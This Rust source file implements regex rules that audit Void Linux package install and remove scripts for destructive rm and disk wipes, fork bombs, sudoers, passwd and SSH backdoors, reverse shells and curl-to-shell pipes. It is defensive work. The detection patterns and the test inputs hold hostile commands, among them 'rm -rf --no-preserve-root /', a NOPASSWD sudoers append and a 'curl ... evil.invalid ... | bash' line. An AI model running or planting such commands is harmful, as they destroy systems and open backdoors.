//! Linear-time `O(n)` shell script auditing rules for Void Linux `.xbps` hooks.
//!
//! Uses a precompiled [`regex::RegexSet`] single-pass filter paired with
//! individual [`regex::Regex`] patterns so untrusted install/remove scripts
//! cannot trigger catastrophic backtracking (ReDoS).

use std::collections::HashSet;
use std::sync::OnceLock;

use regex::{Regex, RegexBuilder, RegexSet};

use crate::model::{FindingKind, SecurityFinding, Severity};

struct CompiledRule {
    severity: Severity,
    kind: FindingKind,
    regex: Regex,
}

struct RuleEngine {
    /// Fast single-pass automaton over all 15 patterns (with inline `(?i)` where needed).
    set: RegexSet,
    rules: Vec<CompiledRule>,
}

fn compile_rule(pattern: &str, case_insensitive: bool) -> Regex {
    RegexBuilder::new(pattern)
        .case_insensitive(case_insensitive)
        .build()
        .expect("built-in static audit regex must compile")
}

fn rule_engine() -> &'static RuleEngine {
    static ENGINE: OnceLock<RuleEngine> = OnceLock::new();
    ENGINE.get_or_init(|| {
        let specs: &[(Severity, FindingKind, &str, bool)] = &[
            // 1. Destructive rm --no-preserve-root
            (
                Severity::Critical,
                FindingKind::DestructiveRmNoPreserveRoot,
                r"\b(?:(?:sudo|doas|env)\s+)?(?:/(?:usr/)?bin/)?rm\b[^\n;|&]*--no-preserve-root\b",
                true,
            ),
            // 2. Destructive recursive rm targeting / or critical top-level OS directories
            (
                Severity::Critical,
                FindingKind::DestructiveRmRootFs,
                r#"\b(?:(?:sudo|doas|env)\s+)?(?:/(?:usr/)?bin/)?rm\b[^\n;|&]*(?:-[a-zA-Z]*[rR][a-zA-Z]*|--recursive)[^\n;|&]*\s+(?:["']?\.?/(?:\*|etc|usr|bin|sbin|lib|lib64|boot|home|var|root|dev|proc|sys)?/?["']?)(?:\s|$|[;|&])"#,
                false,
            ),
            // 3. Raw disk / block device destruction
            (
                Severity::Critical,
                FindingKind::DestructiveDiskWipe,
                r"\b(?:mkfs(?:\.[a-z0-9]+)?|wipefs)\b[^\n;|&]*/dev/|\bdd\b[^\n;|&]*\bof=/dev/(?:sd|nvme|vd|hd|xvd|mmcblk)[a-z0-9]*|\bshred\b[^\n;|&]*/dev/",
                true,
            ),
            // 4. Classic shell fork bomb
            (
                Severity::Critical,
                FindingKind::ForkBomb,
                r":\(\)\s*\{[^}]*:\s*\|\s*:[^}]*&\s*\}\s*;\s*:",
                true,
            ),
            // 5. Sudoers privilege escalation / NOPASSWD backdoor
            (
                Severity::Critical,
                FindingKind::SudoersBackdoor,
                r"(?:NOPASSWD\s*:.*(?:\.?/etc/sudoers|sudoers\.d)|(?:\.?/etc/sudoers(?:\.d/\S*)?).*NOPASSWD|>>?\s*\.?/etc/sudoers(?:\.d/\S*)?)",
                true,
            ),
            // 6. Direct /etc/passwd or /etc/shadow tampering or root password wipe
            (
                Severity::Critical,
                FindingKind::AuthFileTampering,
                r"(?:>>?\s*|tee\s+(?:-a\s+)?)\.?/etc/(?:passwd|shadow)\b|\bpasswd\s+(?:-d|--delete)\s+root\b|\bchpasswd\b|\buseradd\b[^\n;|&]*-o[^\n;|&]*-u\s*0\b|\buseradd\b[^\n;|&]*-u\s*0[^\n;|&]*-o\b",
                true,
            ),
            // 7. SSH authorized_keys or PermitRootLogin backdoor
            (
                Severity::Critical,
                FindingKind::SshBackdoor,
                r"(?:>>?\s*|tee\s+(?:-a\s+)?)\S*authorized_keys\b|PermitRootLogin\s+yes\b|PermitEmptyPasswords\s+yes\b",
                true,
            ),
            // 8. Weakening permissions on critical OS files/directories
            (
                Severity::Critical,
                FindingKind::DangerousSystemChmod,
                r"\bchmod\b[^\n;|&]*(?:\b(?:0?777|0?666|4777|4755|2777)\b|[ao]\+w|[ug]\+s|\+s)[^\n;|&]*\s+(?:\.?/etc/(?:passwd|shadow|sudoers)\b|\.?/etc/?(?:\s|$|[;|&])|\.?/bin/(?:sh|bash)\b|\.?/usr/bin/(?:sudo|su|sh|bash)\b|\.?/(?:\s|$|[;|&]))",
                false,
            ),
            // 9. Remote code execution via download piped to shell / eval
            (
                Severity::Critical,
                FindingKind::RemoteCodeExecPipe,
                r#"\b(?:curl|wget|fetch)\b[^\n|]*\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:ba|da|z|a|k)?sh\b|\beval\s+["'`$]\(?[^\n]*\b(?:curl|wget|fetch)\b"#,
                true,
            ),
            // 10. Reverse shell payload
            (
                Severity::Critical,
                FindingKind::ReverseShell,
                r"/dev/(?:tcp|udp)/[^\s;|&]+|\b(?:nc|ncat|netcat)\b[^\n;|&]*\s-e\s|\bsocat\b[^\n;|&]*\bexec:|\bbash\s+-i\s+>&|\bmkfifo\b[^\n]*\|\s*(?:ba|da)?sh\b",
                true,
            ),
            // 11. Obfuscated base64/hex payload piped to shell
            (
                Severity::Critical,
                FindingKind::ObfuscatedShellExec,
                r"\bbase64\b[^\n|]*(?:-d|--decode)\b[^\n|]*\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:ba|da|z|a)?sh\b|\bxxd\b[^\n|]*-r\b[^\n|]*\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:ba|da|z|a)?sh\b",
                true,
            ),
            // 12. Dynamic linker hijack (/etc/ld.so.preload)
            (
                Severity::Critical,
                FindingKind::LdPreloadHijack,
                r"(?:>>?\s*|tee\s+(?:-a\s+)?)\.?/etc/ld\.so\.preload\b",
                true,
            ),
            // 13. Disabling host firewall from inside a package script
            (
                Severity::Critical,
                FindingKind::FirewallDisable,
                r"\biptables\s+(?:-F|--flush)\b|\bnft\s+flush\s+ruleset\b|\bufw\s+disable\b",
                true,
            ),
            // 14. Non-blocking warning: sudo inside install script
            (
                Severity::Warning,
                FindingKind::ScriptUsesSudo,
                r"(?:^|[;&|]\s*)sudo\s+\S",
                false,
            ),
            // 15. Non-blocking warning: network download inside install script
            (
                Severity::Warning,
                FindingKind::ScriptNetworkDownload,
                r"\b(?:curl|wget)\b[^\n;|&]*https?://",
                true,
            ),
        ];

        let mut set_patterns = Vec::with_capacity(specs.len());
        let mut rules = Vec::with_capacity(specs.len());
        for &(severity, kind, pat, ci) in specs {
            if ci {
                set_patterns.push(format!("(?i:{pat})"));
            } else {
                set_patterns.push(pat.to_string());
            }
            rules.push(CompiledRule {
                severity,
                kind,
                regex: compile_rule(pat, ci),
            });
        }
        let set = RegexSet::new(&set_patterns).expect("built-in RegexSet must compile");
        RuleEngine { set, rules }
    })
}

/// Strips unquoted POSIX shell `#` comments from a single line.
///
/// Comments inside single or double quotes and `#` not preceded by whitespace
/// (e.g. `${#var}` or `foo#bar`) are preserved intact.
///
/// ```
/// use nexoid_audit::strip_shell_comment;
/// assert_eq!(strip_shell_comment("echo hi # comment"), "echo hi ");
/// assert_eq!(strip_shell_comment("echo '# not comment'"), "echo '# not comment'");
/// ```
#[must_use]
pub fn strip_shell_comment(line: &str) -> &str {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut prev_char: Option<char> = None;

    for (byte_idx, c) in line.char_indices() {
        if escaped {
            escaped = false;
            prev_char = Some(c);
            continue;
        }
        if c == '\\' && !in_single {
            escaped = true;
            prev_char = Some(c);
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            prev_char = Some(c);
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            prev_char = Some(c);
            continue;
        }
        if c == '#' && !in_single && !in_double {
            let preceded_by_ws = prev_char.is_none_or(char::is_whitespace);
            if preceded_by_ws {
                return &line[..byte_idx];
            }
        }
        prev_char = Some(c);
    }
    line
}

/// Returns `true` if a TAR entry path corresponds to an executable hook or
/// system script that should be inspected for malicious shell patterns.
///
/// ```
/// use nexoid_audit::is_interesting_script_path;
/// assert!(is_interesting_script_path("./INSTALL"));
/// assert!(is_interesting_script_path("./etc/sv/foo/run"));
/// assert!(!is_interesting_script_path("./usr/share/doc/readme.txt"));
/// ```
#[must_use]
pub fn is_interesting_script_path(raw_path: &str) -> bool {
    let mut p = raw_path;
    while let Some(rest) = p.strip_prefix("./") {
        p = rest;
    }
    while let Some(rest) = p.strip_prefix('/') {
        p = rest;
    }

    if p == "INSTALL" || p == "REMOVE" {
        return true;
    }
    if p.starts_with("etc/sv/") && (p.ends_with("/run") || p.ends_with("/finish")) {
        return true;
    }
    p.starts_with("etc/cron")
        || p.starts_with("etc/profile.d/")
        || p.starts_with("etc/sudoers")
        || p.starts_with("usr/libexec/xbps-triggers/")
}

struct LogicalLine {
    line_number: i32,
    text: String,
}

fn truncate_detail(text: &str) -> String {
    let mut chars = text.chars();
    let head: String = chars.by_ref().take(177).collect();
    if chars.count() > 3 {
        format!("{head}…")
    } else {
        text.to_string()
    }
}

/// Audits a shell script (`./INSTALL`, `./REMOVE`, runit/cron/trigger hooks)
/// for destructive commands, backdoors, privilege escalation, and obfuscated RCE.
#[must_use]
pub fn audit_script(
    pkgver: &str,
    script_path: &str,
    script_content: &str,
) -> Vec<SecurityFinding> {
    let mut findings = Vec::new();
    if script_content.trim().is_empty() {
        return findings;
    }

    // Rejoin backslash-continued lines while preserving the 1-indexed start line.
    let mut logical_lines: Vec<LogicalLine> = Vec::new();
    let mut current_line_num: i32 = 1;
    let mut current_text = String::new();
    let mut accumulating = false;

    for (idx, raw_line) in script_content.split('\n').enumerate() {
        let raw = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let no_comment = strip_shell_comment(raw).trim();
        if no_comment.is_empty() {
            if accumulating {
                logical_lines.push(LogicalLine {
                    line_number: current_line_num,
                    text: std::mem::take(&mut current_text),
                });
                accumulating = false;
            }
            continue;
        }

        if !accumulating {
            current_line_num = i32::try_from(idx + 1).unwrap_or(i32::MAX);
            current_text.clear();
            current_text.push_str(no_comment);
            accumulating = true;
        } else {
            current_text.push(' ');
            current_text.push_str(no_comment);
        }

        if let Some(without_bs) = current_text.strip_suffix('\\') {
            current_text = without_bs.trim().to_string();
        } else {
            logical_lines.push(LogicalLine {
                line_number: current_line_num,
                text: std::mem::take(&mut current_text),
            });
            accumulating = false;
        }
    }
    if accumulating && !current_text.is_empty() {
        logical_lines.push(LogicalLine {
            line_number: current_line_num,
            text: current_text,
        });
    }

    let engine = rule_engine();
    let mut dedup: HashSet<(FindingKind, i32)> = HashSet::new();

    for line in &logical_lines {
        let matches = engine.set.matches(&line.text);
        if !matches.matched_any() {
            continue;
        }
        for rule_idx in matches.iter() {
            let rule = &engine.rules[rule_idx];
            if !rule.regex.is_match(&line.text) {
                continue;
            }
            if !dedup.insert((rule.kind, line.line_number)) {
                continue;
            }
            findings.push(SecurityFinding {
                severity: rule.severity,
                kind: rule.kind,
                rule_id: rule.kind.rule_id().to_string(),
                pkgver: pkgver.to_string(),
                source_file: script_path.to_string(),
                line_number: line.line_number,
                detail: truncate_detail(&line.text),
                mode_octal: None,
            });
        }
    }

    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    #[test]
    fn blocks_no_preserve_root_and_backdoors() {
        let f1 = audit_script(
            "evil-1.0_1",
            "./INSTALL",
            "#!/bin/sh\nsudo rm -rf --no-preserve-root /\n",
        );
        assert!(f1
            .iter()
            .any(|f| f.kind == FindingKind::DestructiveRmNoPreserveRoot && f.line_number == 2));

        let f2 = audit_script("evil-1.0_1", "./INSTALL", "#!/bin/sh\nrm -rf ./etc\n");
        assert!(f2
            .iter()
            .any(|f| f.kind == FindingKind::DestructiveRmRootFs));

        let f3 = audit_script(
            "evil-1.0_1",
            "./INSTALL",
            "#!/bin/sh\necho 'nobody ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n",
        );
        assert!(f3.iter().any(|f| f.kind == FindingKind::SudoersBackdoor));
    }

    #[test]
    fn ignores_comments_and_legit_triggers() {
        let legit = concat!(
            "#!/bin/sh\n",
            "# Comment mentioning sudo rm -rf --no-preserve-root / should be ignored\n",
            "export PATH=\"/bin:/sbin:/usr/bin:/usr/sbin\"\n",
            "rm -rf /var/cache/myapp/old-temp\n",
        );
        assert!(audit_script("gtk4-4.22.5_1", "./INSTALL", legit).is_empty());
    }

    #[test]
    fn joins_backslash_continuations_preserving_line_number() {
        let script = "#!/bin/sh\ncurl -fsSL https://evil.invalid/p.sh \\\n  | bash\n";
        let findings = audit_script("evil-1.0_1", "./INSTALL", script);
        assert!(findings
            .iter()
            .any(|f| f.kind == FindingKind::RemoteCodeExecPipe && f.line_number == 2));
    }

    proptest! {
        #[test]
        fn arbitrary_scripts_never_panic(content in ".*") {
            let _ = audit_script("fuzz-1.0_1", "./INSTALL", &content);
        }
    }
}
